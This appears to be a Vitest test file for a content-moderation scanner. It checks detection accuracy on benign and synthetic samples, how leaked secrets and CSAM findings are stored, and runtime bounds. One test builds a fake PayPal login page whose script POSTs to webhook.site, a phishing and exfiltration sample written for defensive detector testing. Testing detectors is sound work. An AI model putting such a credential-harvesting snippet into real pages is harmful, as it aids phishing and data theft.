import { describe, expect, it } from "vitest";
import { adversarialInputs } from "./corpus/adversarial.ts";
import { benignSamples } from "./corpus/benign.ts";
import { regionalSamples } from "./corpus/benign-regional.ts";
import { POSITIVES } from "./corpus/synthetic.ts";
import { CATEGORIES, HOLDABLE, scanContent, verdictOf, type Category } from "./rules.ts";

const benign = [...benignSamples(), ...regionalSamples()];

/** precision and recall per category over the benign set and the synthetic positives, at "flagged" (any action) and at hold */
export function corpusReport() {
  const rows = CATEGORIES.filter(category => category !== "csam" && category !== "unscannable").map(category => {
    const positives = POSITIVES.filter(item => item.category === category);
    let tp = 0, fp = 0, holdTp = 0, holdFp = 0;
    for (const item of positives) {
      const verdict = scanContent(item.input);
      if (verdict.categories.some(c => c.category === category)) tp++;
      if (verdict.action === "hold" && item.expect === "hold") holdTp++;
    }
    for (const item of [...benign.map(sample => sample.input), ...POSITIVES.filter(p => p.category !== category).map(p => p.input)]) {
      const verdict = scanContent(item);
      if (verdict.categories.some(c => c.category === category)) fp++;
      if (verdict.action === "hold" && verdict.categories.some(c => c.category === category && c.severity === "high")) holdFp++;
    }
    const holds = positives.filter(item => item.expect === "hold").length;
    return { category, positives: positives.length, recall: tp / positives.length, precision: tp + fp ? tp / (tp + fp) : 1, holdRecall: holds ? holdTp / holds : null, holdFalse: holdFp };
  });
  const benignActions = { hold: 0, notify: 0, digest: 0 };
  for (const sample of benign) { const action = scanContent(sample.input).action; if (action) benignActions[action]++; }
  return { rows, benign: benign.length, benignActions };
}

describe("the rules on the corpus", () => {
  it("reaches no hold verdict on 200+ realistic benign artifacts, including an independent reviewer's and regional ones", () => {
    expect(benign.length).toBeGreaterThanOrEqual(200);
    expect(regionalSamples().length).toBeGreaterThanOrEqual(50);
    expect(new Set(benign.map(sample => sample.id)).size).toBe(benign.length);
    const flagged = benign.map(sample => ({ id: sample.id, verdict: scanContent(sample.input) })).filter(item => item.verdict.action);
    expect(flagged.filter(item => item.verdict.action === "hold").map(item => item.id)).toEqual([]);
    // a third-party "Microsoft 365 support" page with a phone number reads like a support scam; telling the admins is right
    expect(flagged.filter(item => item.verdict.action === "notify").map(item => item.id)).toEqual(["benign-edge-m365-helpdesk"]);
    expect(flagged.length / benign.length).toBeLessThan(0.02);
  });

  it("gives every synthetic positive the action its rule is meant to take", () => {
    const wrong = POSITIVES.map(item => ({ id: item.id, expect: item.expect, got: scanContent(item.input).action })).filter(item => item.got !== item.expect);
    expect(wrong).toEqual([]);
    const report = corpusReport();
    console.log(`benign: ${report.benign} samples, actions ${JSON.stringify(report.benignActions)}`);
    console.table(report.rows.map(row => ({ ...row, recall: row.recall.toFixed(2), precision: row.precision.toFixed(2), holdRecall: row.holdRecall === null ? "-" : row.holdRecall.toFixed(2) })));
    for (const row of report.rows) { expect(row.recall).toBe(1); expect(row.holdFalse).toBe(0); }
  });
});

describe("evidence", () => {
  it("never keeps an excerpt for a CSAM finding, and holds at once on one", () => {
    const verdict = verdictOf([{ rule: "csam.codeword", category: "csam", score: 150, excerpt: "must not survive" }, { rule: "secrets.aws_key", category: "secrets", score: 45, excerpt: "AKIA12…(20 chars)" }]);
    expect(verdict.action).toBe("hold");
    expect(verdict.findings.find(item => item.category === "csam")).toEqual({ rule: "csam.codeword", category: "csam", score: 150 });
    expect(HOLDABLE.has("csam")).toBe(true);
  });

  it("shows a leaked secret as its first characters and length only, and ignores documented example keys", () => {
    const key = "sk_live_" + "Zq7Lm2Xv9Rt4Wp8Kc3Hd6Nb1Fy5Gs0Ja";
    const verdict = scanContent({ kind: "doc", format: "pm", title: "env", text: `STRIPE=${key}` });
    expect(verdict.findings[0]).toMatchObject({ rule: "secrets.stripe_live", excerpt: `sk_liv…(${key.length} chars)` });
    expect(JSON.stringify(verdict)).not.toContain(key.slice(10));
    expect(scanContent({ kind: "doc", format: "pm", title: "docs", text: "AKIAIOSFODNN7EXAMPLE and ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx" }).action).toBeNull();
  });

  it("keeps an excerpt short and never the whole content", () => {
    const filler = "lorem ipsum ".repeat(5_000);
    const verdict = scanContent({ kind: "app", format: "html", title: "PayPal", text: `<title>PayPal</title><h1>Log in to PayPal</h1>${filler}<input type="password"><script>fetch("https://webhook.site/x",{method:"POST"})</script>` });
    for (const item of verdict.findings) expect((item.excerpt ?? "").length).toBeLessThanOrEqual(160);
  });

  it("weak signals never add up to a hold", () => {
    expect(verdictOf([25, 25, 25, 25].map((score, n) => ({ rule: `illegal_goods.mention_${n}`, category: "illegal_goods" as Category, score }))).action).toBe("notify");
    expect(verdictOf([{ rule: "phishing.a", category: "phishing", score: 50 }, { rule: "phishing.b", category: "phishing", score: 60 }]).action).toBe("hold");
    expect(verdictOf([{ rule: "spam.a", category: "spam", score: 80 }, { rule: "spam.b", category: "spam", score: 55 }]).action).toBe("notify");
  });
});

describe("bounds", () => {
  it("runs every rule family within its budget on adversarial input: repeated pattern prefixes, long lines, deep nesting", () => {
    const slow: string[] = [];
    for (const { name, text } of adversarialInputs(512 * 1024)) {
      for (const kind of ["app", "doc"] as const) {
        const timings: Record<string, number> = {};
        scanContent({ kind, format: "html", title: "t", text }, null, timings);
        for (const [family, ms] of Object.entries(timings)) if (ms > 1_000) slow.push(`${kind} ${name} ${family} ${Math.round(ms)} ms`);
      }
    }
    expect(slow).toEqual([]);
  }, 120_000);

  // a runaway pattern takes minutes; shared CI runners take 3 to 4 s for what a laptop does in under 1
  const BOUND_MS = process.env.CI ? 10_000 : 3_000;
  it("scans 2 MB of the worst inputs, and a 4 MB doc, in bounded time, reading at most the limits", () => {
    const worst = adversarialInputs(2 * 1024 * 1024).filter(item => /"sk-"|"123-45-"|"<iframe "|"xn--"|"<h1>"|"<script "|"\{\/\* "|"<a-"/.test(item.name));
    expect(worst.length).toBeGreaterThanOrEqual(6);
    for (const { text } of worst) {
      const started = performance.now();
      scanContent({ kind: "app", format: "html", title: "x", text: text + "x".repeat(1024 * 1024) });
      expect(performance.now() - started).toBeLessThan(BOUND_MS);
    }
    const started = performance.now();
    scanContent({ kind: "doc", format: "pm", title: "x", text: "in stock order now price list ".repeat(100_000) + "word ".repeat(1_000_000) });
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
  }, 60_000);
});
